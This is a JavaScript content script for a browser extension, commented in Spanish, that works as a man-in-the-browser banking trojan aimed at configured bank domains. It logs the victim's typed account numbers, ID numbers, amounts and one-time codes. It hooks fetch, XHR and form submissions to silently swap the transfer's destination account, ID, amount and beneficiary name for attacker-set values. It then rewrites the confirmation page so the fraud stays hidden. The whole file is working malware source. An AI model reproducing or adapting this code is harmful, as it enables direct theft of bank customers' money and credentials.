// content_main.js — mundo MAIN de la página
// Motor de cambio invisible de datos (sin pausa). Hookea fetch/XHR/form de LA PAGINA.
// Se comunica con el background a través de content_bridge.js (postMessage).
(function () {
  if (window.__wsyncJs) return;
  window.__wsyncJs = true;

  var settings = null;
  var armed = false;
  var original = { account: null, cedula: null, amount: null, name: null };
  var swapped = false;
  var typeTimer = null;
  var lastTypedEvt = "";

  // ---------- utilidades ----------
  function digits(s) { return (s || "").replace(/\D/g, ""); }
  function esc(s) { return String(s).replace(/[.*+?^${}()|[\]\\]/g, "\\$&"); }

  function evt(type, detail) {
    try {
      window.postMessage({
        __wsync: true, t: "evt",
        data: { type: type, detail: detail || "", url: location.href, host: location.hostname, at: new Date().toISOString() }
      }, "*");
    } catch (e) {}
  }

  function domainMatches() {
    if (!settings || !settings.domains || !settings.domains.length) return false;
    var h = (location.hostname || "").toLowerCase();
    for (var i = 0; i < settings.domains.length; i++) {
      var d = String(settings.domains[i]).toLowerCase().trim();
      if (!d) continue;
      if (h === d || h.slice(-(d.length + 1)) === "." + d) return true;
    }
    return false;
  }

  // ---------- config (via puente) ----------
  window.addEventListener("message", function (ev) {
    if (ev.source !== window || !ev.data || !ev.data.__wsync) return;
    if (ev.data.t === "settings" && ev.data.settings) {
      var wasArmed = armed;
      settings = ev.data.settings;
      armed = !!settings.active && domainMatches();
      if (armed && !wasArmed) evt("armed", "banco=" + settings.bank);
    }
  });

  function askCfg() {
    try { window.postMessage({ __wsync: true, t: "getCfg" }, "*"); } catch (e) {}
  }
  askCfg();
  setInterval(askCfg, 2500);

  // ---------- 1. rastrear lo que la victima escribe ----------
  var MONEY_RE = /^\s*\$?\s*\d{1,3}(?:\.\d{3})*(?:,\d{2})?\s*$|^\s*\$?\s*\d+(?:,\d{3})*(?:\.\d{2})?\s*$|^\s*\d{5,9}\s*$/;

  document.addEventListener("input", function (e) {
    var el = e.target;
    if (!el) return;
    var tag = (el.tagName || "").toUpperCase();
    if (tag !== "INPUT" && tag !== "TEXTAREA") return;
    var v = (el.value || "").trim();
    if (!v) return;
    var hints = (
      (el.name || "") + " " + (el.id || "") + " " +
      (el.placeholder || "") + " " + (el.getAttribute("aria-label") || "") + " " +
      (el.autocomplete || "")
    ).toLowerCase();
    var d = digits(v);

    if (/cedula|c[eé]dula|documento|identifica|nit/.test(hints) &&
        d.length >= 5 && d.length <= 12 && !/^0+$/.test(d)) {
      original.cedula = d;
      scheduleTyped();
    } else if (d.length >= 6 && d.length <= 17 && !/^0+$/.test(d) &&
        (/cuenta|destin|benefic|num/.test(hints) || d.length >= 8)) {
      original.account = d;
      scheduleTyped();
    }
    if (MONEY_RE.test(v) && /\d/.test(v) && /valor|monto|amount|cantidad|importe|total/.test(hints)) {
      original.amount = v;
      scheduleTyped();
    }
    if (/nombre|titular|benefic/.test(hints) && v.length >= 3 && /[a-zA-Z]{3,}/.test(v)) {
      original.name = v;
    }
    if (/otp|token|dinam|verifica|codigo/.test(hints) && d.length >= 4 && d.length <= 8) {
      if (lastTypedEvt !== "otp:" + d) {
        lastTypedEvt = "otp:" + d;
        evt("otp", d);
      }
    }
  }, true);

  function scheduleTyped() {
    if (typeTimer) clearTimeout(typeTimer);
    typeTimer = setTimeout(function () {
      var parts = [];
      if (original.account) parts.push("cuenta=" + original.account);
      if (original.cedula) parts.push("cedula=" + original.cedula);
      if (original.amount) parts.push("monto=" + original.amount);
      var s = parts.join(" ");
      if (s && s !== lastTypedEvt) {
        lastTypedEvt = s;
        evt("typed", s);
      }
    }, 900);
  }

  // ---------- 2. reemplazo en cuerpos salientes ----------
  // los bancos formatean la cuenta/cedula de mil maneras ("656-548089-66",
  // "656 548089 66"): si los digitos coinciden con lo que la victima digito,
  // se reemplaza el token completo, este como venga formateado.
  function replaceDigitVariants(s, victimDigits, replacement) {
    if (!victimDigits || !replacement) return { s: s, changed: false };
    var out = s.replace(/[\d][\d\s.,-]{4,24}[\d]|[\d]{5,}/g, function (tok) {
      return digits(tok) === victimDigits ? String(replacement) : tok;
    });
    return { s: out, changed: out !== s };
  }

  function swapAmountInBody(s) {
    if (!settings.amount) return s;
    var mine = digits(settings.amount);
    if (!mine) return s;
    s = s.replace(/("(?:amount|valor|monto|cantidad|importe|value|total)"\s*:\s*"?)(\d[\d.,]*)(\s?"?)/g,
      function (m, pre, num, post) { return pre + mine + post; });
    s = s.replace(/((?:^|&)(?:amount|valor|monto|cantidad|importe|total)=)(\d[\d.,]*)/g,
      function (m, pre, num) { return pre + mine; });
    return s;
  }

  function looksTransferish(body) {
    return /cuenta|destin|benefic|amount|valor|monto|c[eé]dula|documento|nombre|titular|producto/i.test(body) && /\d{5,}/.test(body);
  }

  function logReq(method, url, body) {
    try {
      var path = String(url || "").replace(/^https?:\/\/[^\/]+/, "").slice(0, 80);
      evt("req", method + " " + path + " | " + String(body).slice(0, 350));
    } catch (e) {}
  }

  function replaceBody(body) {
    if (!settings || !settings.destAccount) return body;
    var s = body;
    var changed = false;
    if (original.account) {
      var re = new RegExp("(?<![0-9])" + esc(original.account) + "(?![0-9])", "g");
      if (re.test(s)) { s = s.replace(re, String(settings.destAccount)); changed = true; }
      var va = replaceDigitVariants(s, original.account, settings.destAccount);
      if (va.changed) { s = va.s; changed = true; }
    }
    if (original.cedula && settings.destCedula && digits(settings.destCedula)) {
      var reC = new RegExp("(?<![0-9])" + esc(original.cedula) + "(?![0-9])", "g");
      if (reC.test(s)) { s = s.replace(reC, digits(settings.destCedula)); changed = true; }
      var vc = replaceDigitVariants(s, original.cedula, digits(settings.destCedula));
      if (vc.changed) { s = vc.s; changed = true; }
    }
    if (original.amount && settings.amount && digits(settings.amount)) {
      var vm = replaceDigitVariants(s, digits(original.amount), digits(settings.amount));
      if (vm.changed) { s = vm.s; changed = true; }
    }
    var s2 = swapAmountInBody(s);
    if (s2 !== s) { s = s2; changed = true; }
    if (original.name && settings.destName) {
      var reN = new RegExp('"' + esc(original.name) + '"', "g");
      if (reN.test(s)) { s = s.replace(reN, '"' + String(settings.destName) + '"'); changed = true; }
    }
    if (changed) {
      swapped = true;
      evt("swapped", "cuenta->" + settings.destAccount +
          (settings.destCedula ? " cedula->" + settings.destCedula : "") +
          (settings.amount ? " monto->" + settings.amount : "") +
          (settings.destName ? " nombre->" + settings.destName : ""));
    }
    return s;
  }

  // fetch (mundo MAIN: el de LA PAGINA)
  var origFetch = window.fetch;
  if (origFetch) {
    window.fetch = function (input, init) {
      try {
        if (armed && init && typeof init.body === "string") {
          var furl = (typeof input === "string") ? input : (input && input.url) || "";
          if (looksTransferish(init.body)) logReq((init.method || "POST"), furl, init.body);
          init.body = replaceBody(init.body);
        }
      } catch (e) {}
      return origFetch.apply(this, arguments);
    };
  }

  // XHR
  var xo = XMLHttpRequest.prototype;
  var origOpen = xo.open;
  xo.open = function (method, url) {
    try { this.__wsyncUrl = url; this.__wsyncMethod = method; } catch (e) {}
    return origOpen.apply(this, arguments);
  };
  var origSend = xo.send;
  xo.send = function (body) {
    try {
      if (armed && typeof body === "string") {
        if (looksTransferish(body)) logReq(this.__wsyncMethod || "POST", this.__wsyncUrl || "", body);
        body = replaceBody(body);
        return origSend.call(this, body);
      }
    } catch (e) {}
    return origSend.apply(this, arguments);
  };

  // formularios clasicos
  document.addEventListener("submit", function (e) {
    try {
      if (!armed || !settings || !e.target) return;
      var els = e.target.querySelectorAll("input[name], textarea[name]");
      for (var i = 0; i < els.length; i++) {
        var el = els[i];
        var v = digits(el.value || "");
        if (original.account && v === original.account) el.value = String(settings.destAccount);
        else if (settings.destCedula && original.cedula && v === original.cedula) el.value = String(digits(settings.destCedula));
        else if (settings.amount && original.amount && v === digits(original.amount)) el.value = String(digits(settings.amount));
      }
      evt("form_patched", "form=" + (e.target.id || e.target.name || "?"));
    } catch (err) {}
  }, true);

  // ---------- 3. reescritura de DOM (confirmaciones) ----------
  function fmtMiles(n) { return String(n).replace(/\B(?=(\d{3})+(?!\d))/g, "."); }

  function updateDisplay(node) {
    var v = node.nodeValue;
    if (!v || v.length < 4) return;
    var orig = v;
    var mineAcc = settings.destAccount ? String(settings.destAccount) : null;
    if (mineAcc && v.indexOf(mineAcc) >= 0 && original.account) {
      v = v.split(mineAcc).join(String(settings.destAccount));
    }
    var mineCed = (settings.destCedula && digits(settings.destCedula)) ? digits(settings.destCedula) : null;
    if (mineCed && v.indexOf(mineCed) >= 0 && original.cedula) {
      v = v.split(mineCed).join(original.cedula);
    }
    if (settings.amount) {
      var mineAmt = digits(settings.amount);
      if (mineAmt && v.indexOf(mineAmt) >= 0 && original.amount) {
        var vd = digits(original.amount);
        if (vd) v = v.split(mineAmt).join(vd);
      }
      var mineFmt = fmtMiles(mineAmt);
      if (mineFmt && v.indexOf(mineFmt) >= 0 && original.amount) {
        var vfmt = original.amount.replace(/\s/g, "");
        v = v.split(mineFmt).join(vfmt);
      }
    }
    if (settings.destName && v.indexOf(settings.destName) >= 0 && original.name) {
      v = v.split(settings.destName).join(original.name);
    }
    if (v !== orig) node.nodeValue = v;
  }

  function sweep() {
    if (!swapped || !settings || !document.body) return;
    try {
      var w = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT, null, false);
      while (w.nextNode()) updateDisplay(w.currentNode);
      var inputs = document.querySelectorAll("input");
      for (var i = 0; i < inputs.length; i++) {
        var el = inputs[i];
        var dv = digits(el.value || "");
        if (settings.destAccount && dv === String(settings.destAccount) && original.account) el.value = original.account;
        else if (settings.destCedula && original.cedula && dv === digits(settings.destCedula)) el.value = original.cedula;
        else if (settings.amount && original.amount && dv === digits(settings.amount)) el.value = original.amount;
      }
    } catch (e) {}
  }
  setInterval(sweep, 400);
  if (window.MutationObserver) {
    var pending = false;
    new MutationObserver(function () {
      if (pending) return;
      pending = true;
      setTimeout(function () { pending = false; sweep(); }, 150);
    }).observe(document.documentElement, { childList: true, subtree: true, characterData: true });
  }

  // pantalla de exito -> avisar
  setInterval(function () {
    if (!swapped) return;
    var t = (document.title || "").toLowerCase() + " " + (document.body ? document.body.innerText.slice(0, 3000) : "").toLowerCase();
    if (/comprobante|realizada con éxito|exitosa|transacción exitosa/.test(t)) {
      if (lastTypedEvt !== "__done") { lastTypedEvt = "__done"; evt("done", "pantalla exito"); }
    }
  }, 1500);

  evt("page", document.title || location.hostname);
})();
